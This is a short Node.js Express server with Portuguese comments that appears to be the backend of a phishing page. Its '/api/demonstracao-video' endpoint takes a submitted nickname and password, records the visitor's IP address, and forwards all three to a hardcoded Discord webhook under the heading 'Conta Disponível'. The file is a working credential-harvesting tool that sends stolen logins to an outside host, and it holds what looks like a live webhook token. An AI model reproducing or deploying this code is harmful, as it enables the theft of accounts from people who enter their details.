const express = require('express');
const axios = require('axios');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// Sua URL do Webhook do Discord
const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1537975738831994960/Ag0Zg-nDxbPGTWKKJ8UfRExrjn9_UsuKAKI0VMRMXGToIPqmxQz3of0IOa2niNNnUPti";

app.post('/api/demonstracao-video', (req, res) => {
    // Captura o IP do usuário através dos cabeçalhos do servidor em nuvem (Render)
    const ipUsuario = req.headers['x-forwarded-for'] || req.socket.remoteAddress;

    const { nick, senha } = req.body;

    if (!nick || !senha) {
        return res.status(400).json({ sucesso: false, mensagem: "Campos obrigatórios ausentes." });
    }

    // Envia o Nick, Senha e IP de forma contínua para o Discord
    axios.post(DISCORD_WEBHOOK_URL, {
        content: `📝 **[Conta Disponível]**\n**Identificador:** ${nick}\n**Chave:** ${senha}\n**Origem IP:** ${ipUsuario}`
    })
    .then(() => {
        res.json({ sucesso: true, mensagem: "Log enviado ao Discord." });
    })
    .catch((erro) => {
        console.error("Erro ao conectar com a API externa:", erro.message);
        res.status(500).json({ sucesso: false, erro: "Falha na conexão com o Webhook." });
    });
});

app.listen(PORT, () => {
    console.log(`SISTEMA ONLINE! Porta: ${PORT}`);
});
